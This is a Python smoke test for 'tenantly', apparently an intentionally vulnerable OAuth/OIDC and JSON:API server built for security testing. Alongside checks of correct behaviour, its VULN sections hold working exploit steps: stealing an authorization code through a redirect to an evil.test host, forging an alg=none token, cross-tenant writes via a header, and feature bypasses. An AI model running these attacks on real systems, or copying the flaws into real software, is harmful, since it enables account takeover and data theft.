"""Smoke test for tenantly: OAuth 2.0 / OIDC flows, JSON:API resource server, and every VULN."""
import base64
import hashlib
import json
import re
import secrets
import sys
import urllib.parse

from lib import Client, check, done, section

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8085"
ISSUER = "http://127.0.0.1:8085"
CB = f"{ISSUER}/app/callback"
JA = "application/vnd.api+json"
c = Client(BASE)


def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def claims(jwt):
    p = jwt.split(".")[1]
    return json.loads(base64.urlsafe_b64decode(p + "=" * (-len(p) % 4)))


def sso(email, pw):
    s = Client(BASE)
    csrf = re.search(r'name="csrf" value="([^"]+)"', s.get("/login").text).group(1)
    r = s.post("/login", form={"csrf": csrf, "email": email, "password": pw, "return_to": "/app"})
    return s, r


def authorize(s, client="tenantly-web", scope="openid profile email offline_access projects:read projects:write tasks:read tasks:write members:admin",
              redirect=CB, method="S256", **extra):
    v = secrets.token_urlsafe(32)
    q = {"response_type": "code", "client_id": client, "redirect_uri": redirect, "scope": scope, "state": "st-1", "nonce": "n-1", **extra}
    if method:
        q["code_challenge"] = b64u(hashlib.sha256(v.encode()).digest()) if method == "S256" else v
        q["code_challenge_method"] = method
    return s.get("/oauth/authorize?" + urllib.parse.urlencode(q)), v


def qparams(r):
    return {k: v[0] for k, v in urllib.parse.parse_qs(urllib.parse.urlsplit(r.header("Location")).query).items()}


def token(form, basic=None):
    h = {"Authorization": "Basic " + base64.b64encode(basic.encode()).decode()} if basic else {}
    return c.post("/oauth/token", form=form, headers=h)


def login_tokens(email, pw, **kw):
    s, _ = sso(email, pw)
    r, v = authorize(s, **kw)
    code = qparams(r)["code"]
    return token({"grant_type": "authorization_code", "code": code, "client_id": "tenantly-web", "redirect_uri": CB, "code_verifier": v}).json()


def api(method, path, tok, body=None, headers=None, ctype=JA):
    h = {"Authorization": f"Bearer {tok}", **(headers or {})}
    if body is not None:
        h["Content-Type"] = ctype
    return c.request(method, path, body=json.dumps(body) if body is not None else None, headers=h)


section("OIDC discovery and login")
d = c.get("/.well-known/openid-configuration").json()
check("discovery", d["issuer"] == ISSUER and d["code_challenge_methods_supported"] == ["S256"])
jwks = c.get("/oauth/jwks.json").json()["keys"][0]
check("JWKS RS256 key", jwks["kty"] == "RSA" and jwks["kid"].startswith("tn-"))
s = Client(BASE)
r, _ = authorize(s)
check("authorize without session -> 302 /login?return_to=", r.status == 302 and r.header("Location").startswith(ISSUER + "/login?return_to=%2Foauth%2Fauthorize"))
_, r = sso("olivia@acme.test", "nope")
check("wrong password -> 422", r.status == 422 and "Wrong email or password" in r.text)
s = Client(BASE)
s.get("/login")
pre = s.cookies["tn_sso"]
csrf = re.search(r'name="csrf" value="([^"]+)"', s.get("/login").text).group(1)
check("login without csrf -> 403", s.post("/login", form={"email": "olivia@acme.test", "password": "olivia-pass"}).status == 403)
r = s.post("/login", form={"csrf": csrf, "email": "olivia@acme.test", "password": "olivia-pass", "return_to": "//evil.test"})
check("login -> 303, session rotated, offsite return_to ignored", r.status == 303 and r.header("Location") == ISSUER + "/app" and s.cookies["tn_sso"] != pre)

section("authorization code + PKCE")
r, v = authorize(s)
q = qparams(r)
check("first-party client: no consent, code + state", r.status == 302 and r.header("Location").startswith(CB) and q["state"] == "st-1" and q["code"].startswith("ac_"))
bad = token({"grant_type": "authorization_code", "code": q["code"], "client_id": "tenantly-web", "redirect_uri": CB, "code_verifier": "wrong"})
check("wrong code_verifier -> 400 invalid_grant", bad.status == 400 and bad.json()["error"] == "invalid_grant")
r, v = authorize(s)
code = qparams(r)["code"]
t = token({"grant_type": "authorization_code", "code": code, "client_id": "tenantly-web", "redirect_uri": CB, "code_verifier": v})
tk = t.json()
check("token response", t.status == 200 and t.header("Cache-Control") == "no-store" and {"access_token", "id_token", "refresh_token"} <= tk.keys())
check("RateLimit headers on token endpoint", t.header("RateLimit-Limit") == "30" and t.header("RateLimit-Remaining") is not None)
idt = claims(tk["id_token"])
check("id_token aud/nonce/email", idt["aud"] == "tenantly-web" and idt["nonce"] == "n-1" and idt["email"] == "olivia@acme.test")
check("access token typ at+jwt", json.loads(base64.urlsafe_b64decode(tk["access_token"].split(".")[0] + "==")).get("typ") == "at+jwt")
r = token({"grant_type": "authorization_code", "code": code, "client_id": "tenantly-web", "redirect_uri": CB, "code_verifier": v})
check("code reuse -> invalid_grant", r.status == 400 and r.json()["error"] == "invalid_grant")
r, _ = authorize(s, method=None)
check("public client without code_challenge -> error redirect", "error=invalid_request" in r.header("Location"))
r, _ = authorize(s, scope="openid admin:everything")
check("unknown scope -> invalid_scope redirect", "error=invalid_scope" in r.header("Location"))
check("unregistered redirect_uri -> 400 page (no redirect)", authorize(s, redirect="https://evil.test/cb")[0].status == 400)
ui = c.get("/oauth/userinfo", headers={"Authorization": "Bearer " + tk["access_token"]}).json()
check("userinfo", ui["email"] == "olivia@acme.test" and {"tenant": "acme", "role": "owner"} in ui["tenants"])

section("refresh rotation and revocation")
r1 = token({"grant_type": "refresh_token", "refresh_token": tk["refresh_token"], "client_id": "tenantly-web"}).json()
check("refresh rotates", r1["refresh_token"] != tk["refresh_token"])
r = token({"grant_type": "refresh_token", "refresh_token": tk["refresh_token"], "client_id": "tenantly-web"})
check("old refresh token reuse -> invalid_grant", r.status == 400 and "reuse" in r.json()["error_description"])
r = token({"grant_type": "refresh_token", "refresh_token": r1["refresh_token"], "client_id": "tenantly-web"})
check("reuse revokes the whole family", r.status == 400 and "revoked" in r.json()["error_description"])
r = token({"grant_type": "refresh_token", "refresh_token": r1["refresh_token"], "client_id": "tenantly-web", "scope": "openid members:admin"})
check("scope cannot widen on refresh (or family revoked)", r.status == 400)
check("revoke access token", c.post("/oauth/revoke", form={"token": r1["access_token"]}).status == 200)
r = api("GET", "/api/t/acme/projects", r1["access_token"])
check("revoked access token -> 401 invalid_token", r.status == 401 and 'error="invalid_token"' in r.header("WWW-Authenticate"))

section("confidential and machine clients")
s2, _ = sso("marco@acme.test", "marco-pass")
r, _ = authorize(s2, client="reportly", scope="openid email projects:read", redirect="https://reportly.example/cb", method=None)
check("third-party client -> consent page", r.status == 200 and "Reportly" in r.text and "Allow" in r.text)
txn = re.search(r'name="txn" value="([^"]+)"', r.text).group(1)
csrf2 = re.search(r'name="csrf" value="([^"]+)"', r.text).group(1)
r = s2.post("/oauth/authorize/consent", form={"csrf": csrf2, "txn": txn, "decision": "deny"})
check("deny -> access_denied redirect", "error=access_denied" in r.header("Location"))
r, _ = authorize(s2, client="reportly", scope="openid email projects:read", redirect="https://reportly.example/cb", method=None)
txn = re.search(r'name="txn" value="([^"]+)"', r.text).group(1)
r = s2.post("/oauth/authorize/consent", form={"csrf": csrf2, "txn": txn, "decision": "approve"})
code = qparams(r)["code"]
r = token({"grant_type": "authorization_code", "code": code, "redirect_uri": "https://reportly.example/cb"}, basic="reportly:wrong")
check("bad client secret -> 401 invalid_client + WWW-Authenticate Basic", r.status == 401 and r.header("WWW-Authenticate", ) == 'Basic realm="tenantly"')
r = token({"grant_type": "authorization_code", "code": code, "redirect_uri": "https://reportly.example/cb"}, basic="reportly:reportly-secret-9d2")
check("reportly code exchange (Basic auth)", r.status == 200 and "projects:read" in r.json()["scope"])
rep = r.json()["access_token"]
r = api("POST", "/api/t/acme/tasks", rep, {"data": {"type": "tasks", "attributes": {"title": "x"}}})
check("reportly token lacks tasks:write -> 403 insufficient_scope", r.status == 403 and 'error="insufficient_scope"' in r.header("WWW-Authenticate") and 'scope="tasks:write"' in r.header("WWW-Authenticate"))
bot = token({"grant_type": "client_credentials", "client_id": "ci-bot", "client_secret": "cibot-secret-41f", "scope": "tasks:read tasks:write"})
check("client_credentials (client_secret_post)", bot.status == 200 and "refresh_token" not in bot.json())
bot = bot.json()["access_token"]
check("bot reads acme tasks", api("GET", "/api/t/acme/tasks", bot).status == 200)
check("bot not a member of globex -> 403", api("GET", "/api/t/globex/tasks", bot).json()["errors"][0]["code"] == "not_a_member")
check("grant not allowed for client -> unauthorized_client", token({"grant_type": "client_credentials", "client_id": "tenantly-web"}).json()["error"] == "unauthorized_client")
check("JSON body at token endpoint -> 400", c.post("/oauth/token", json_body={"grant_type": "client_credentials"}).status == 400)
codes = [token({"grant_type": "client_credentials", "client_id": "rl-probe"}).status for _ in range(31)]
check("token endpoint rate limit -> 429", codes[-1] == 429 and codes[0] == 401)

section("authorization-server VULNs")
r, _ = authorize(s2, client="reportly", scope="openid email projects:read", redirect="https://reportly.example.evil.test/steal", method=None)
check("VULN-01 redirect_uri prefix match reaches consent", r.status == 200 and "reportly.example.evil.test" in r.text)
txn = re.search(r'name="txn" value="([^"]+)"', r.text).group(1)
r = s2.post("/oauth/authorize/consent", form={"csrf": csrf2, "txn": txn, "decision": "approve"})
check("VULN-01 code delivered to attacker host", r.header("Location").startswith("https://reportly.example.evil.test/steal?code="))
stolen = qparams(r)["code"]
r = token({"grant_type": "authorization_code", "code": stolen, "client_id": "tenantly-web", "redirect_uri": "https://reportly.example.evil.test/steal"})
check("VULN-03 reportly's code redeemed by public client without secret", r.status == 200 and claims(r.json()["access_token"])["sub"] == "u_marco")
r, v = authorize(s, method="plain")
q = qparams(r)
r = token({"grant_type": "authorization_code", "code": q["code"], "client_id": "tenantly-web", "redirect_uri": CB, "code_verifier": v})
check("VULN-02 PKCE plain accepted", r.status == 200)
r = c.get("/oauth/authorize?" + urllib.parse.urlencode({"client_id": "nope", "redirect_uri": "https://evil.test/x", "response_type": "code"}))
check("VULN-08 unknown client -> redirect to arbitrary URI", r.status == 302 and r.header("Location").startswith("https://evil.test/x?error=invalid_client"))
check("unknown client without redirect_uri -> 400", c.get("/oauth/authorize?client_id=nope").status == 400)

section("JSON:API resource server")
olivia = login_tokens("olivia@acme.test", "olivia-pass")["access_token"]
marco = login_tokens("marco@acme.test", "marco-pass")["access_token"]
greta = login_tokens("greta@globex.test", "greta-pass")["access_token"]
r = c.get("/api/t/acme/projects")
check("no token -> 401 Bearer", r.status == 401 and r.header("WWW-Authenticate").startswith("Bearer") and r.header("Content-Type") == JA)
r = api("GET", "/api/t/acme/projects", olivia[:-4] + "AAAA")
check("bad signature -> 401 invalid_token", r.status == 401 and "invalid_token" in r.header("WWW-Authenticate"))
r = api("GET", "/api/t/globex/projects", marco)
check("other tenant -> 403 not_a_member", r.status == 403 and r.json()["errors"][0]["code"] == "not_a_member")
check("unknown tenant -> 404", api("GET", "/api/t/initech/projects", marco).status == 404)
r = api("GET", "/api/t/acme/projects", marco).json()
check("member: budget hidden", r["meta"]["total"] == 3 and all("budget" not in p["attributes"] for p in r["data"]))
r = api("GET", "/api/t/acme/projects", olivia).json()
check("owner: budget shown", all("budget" in p["attributes"] for p in r["data"]))
r = api("GET", "/api/t/acme/projects?fields%5Bprojects%5D=name,budget", marco).json()
check("VULN-06 sparse fieldset exposes budget to member", r["data"][0]["attributes"].get("budget") is not None)
r = api("GET", "/api/t/acme/projects?fields%5Bprojects%5D=name,secret", marco)
check("unknown sparse field -> 400 with source.parameter", r.status == 400 and r.json()["errors"][0]["source"]["parameter"] == "fields[projects]")
r = api("GET", "/api/t/acme/projects?filter%5Bstatus%5D=active&sort=-createdAt&page%5Bsize%5D=1&include=tasks", marco).json()
check("filter + sort + page + include", r["meta"]["total"] == 2 and r["data"][0]["id"] == "p_a3" and "next" in r["links"] and r["included"][0]["type"] == "tasks")
nxt = r["links"]["next"].replace(ISSUER, "")
r2 = api("GET", nxt, marco).json()
check("next link works and keeps filters", r2["data"][0]["id"] == "p_a1" and "prev" in r2["links"])
check("sort by hidden field -> 400", api("GET", "/api/t/acme/projects?sort=budget", marco).status == 400)

r = api("POST", "/api/t/acme/tasks", marco, {"data": {"type": "tasks", "attributes": {"title": "t"}}}, ctype="application/json")
check("wrong media type -> 415", r.status == 415)
r = api("POST", "/api/t/acme/tasks", marco, {"data": {"type": "tasks", "attributes": {"title": ""}, "relationships": {"project": {"data": {"type": "projects", "id": "p_a1"}}}}})
check("validation -> 422 with source.pointer", r.status == 422 and r.json()["errors"][0]["source"]["pointer"] == "/data/attributes/title")
r = api("POST", "/api/t/acme/tasks", marco, {"data": {"type": "tasks", "attributes": {"title": "Write release notes"}, "relationships": {"project": {"data": {"type": "projects", "id": "p_a1"}}}}})
check("create task -> 201 + Location + ETag", r.status == 201 and "/api/t/acme/tasks/t_" in r.header("Location") and r.header("ETag"))
tid = r.json()["data"]["id"]
body = {"data": {"type": "tasks", "id": tid, "attributes": {"status": "done"}}}
check("PATCH without If-Match -> 428", api("PATCH", f"/api/t/acme/tasks/{tid}", marco, body).status == 428)
et = api("GET", f"/api/t/acme/tasks/{tid}", marco).header("ETag")
r = api("PATCH", f"/api/t/acme/tasks/{tid}", marco, body, headers={"If-Match": et})
check("PATCH with If-Match -> 200 + new ETag", r.status == 200 and r.header("ETag") != et)
check("stale If-Match -> 412", api("PATCH", f"/api/t/acme/tasks/{tid}", marco, body, headers={"If-Match": et}).status == 412)
check("member DELETE task -> 403", api("DELETE", f"/api/t/acme/tasks/{tid}", marco).status == 403)
check("member creates project -> 403", api("POST", "/api/t/acme/projects", marco, {"data": {"type": "projects", "attributes": {"name": "x"}}}).status == 403)
check("member lists members -> 403", api("GET", "/api/t/acme/members", marco).status == 403)
r = api("GET", "/api/t/acme/members", olivia)
check("owner lists members", r.status == 200 and len(r.json()["data"]) == 3)
check("owner role cannot be changed -> 422", api("PATCH", "/api/t/acme/members/u_olivia", olivia, {"data": {"type": "members", "attributes": {"role": "member"}}}).status == 422)
check("CORS: allowed origin only", api("GET", "/api/t/acme", olivia, headers={"Origin": "https://evil.test"}).header("Access-Control-Allow-Origin") is None
      and api("GET", "/api/t/acme", olivia, headers={"Origin": "https://app.tenantly.test"}).header("Access-Control-Allow-Origin") == "https://app.tenantly.test")

section("resource-server VULNs")
r = api("POST", "/api/t/acme/tasks", marco, {"data": {"type": "tasks", "attributes": {"title": "planted by marco"}, "relationships": {"project": {"data": {"type": "projects", "id": "p_g1"}}}}}, headers={"X-Tenant": "globex"})
check("VULN-05 X-Tenant writes into another tenant", r.status == 201 and "/api/t/globex/" in r.header("Location"))
check("VULN-05 greta sees the planted task", any(t["attributes"]["title"] == "planted by marco" for t in api("GET", "/api/t/globex/tasks", greta).json()["data"]))
hdr = b64u(json.dumps({"alg": "none", "typ": "at+jwt"}).encode())
forged = hdr + "." + b64u(json.dumps({"iss": ISSUER, "sub": "u_greta", "aud": "tenantly-api", "scope": "projects:read members:admin", "exp": 4102444800}).encode()) + "."
r = api("GET", "/api/t/globex/members", forged)
check("VULN-04 alg=none token accepted (forged as greta)", r.status == 200 and any(m["id"] == "u_greta" for m in r.json()["data"]))
check("automations off for acme -> 403 feature_not_enabled", api("GET", "/api/t/acme/automations", olivia).json()["errors"][0]["code"] == "feature_not_enabled")
check("automations on for globex (beta)", api("GET", "/api/t/globex/automations", greta).status == 200)
r = api("POST", "/api/t/acme/automations", olivia, {"data": {"type": "automations", "attributes": {"trigger": "task.done", "action": "archive"}}}, headers={"X-Preview": "automations"})
check("VULN-07 X-Preview enables beta feature for non-beta tenant", r.status == 201)
done()
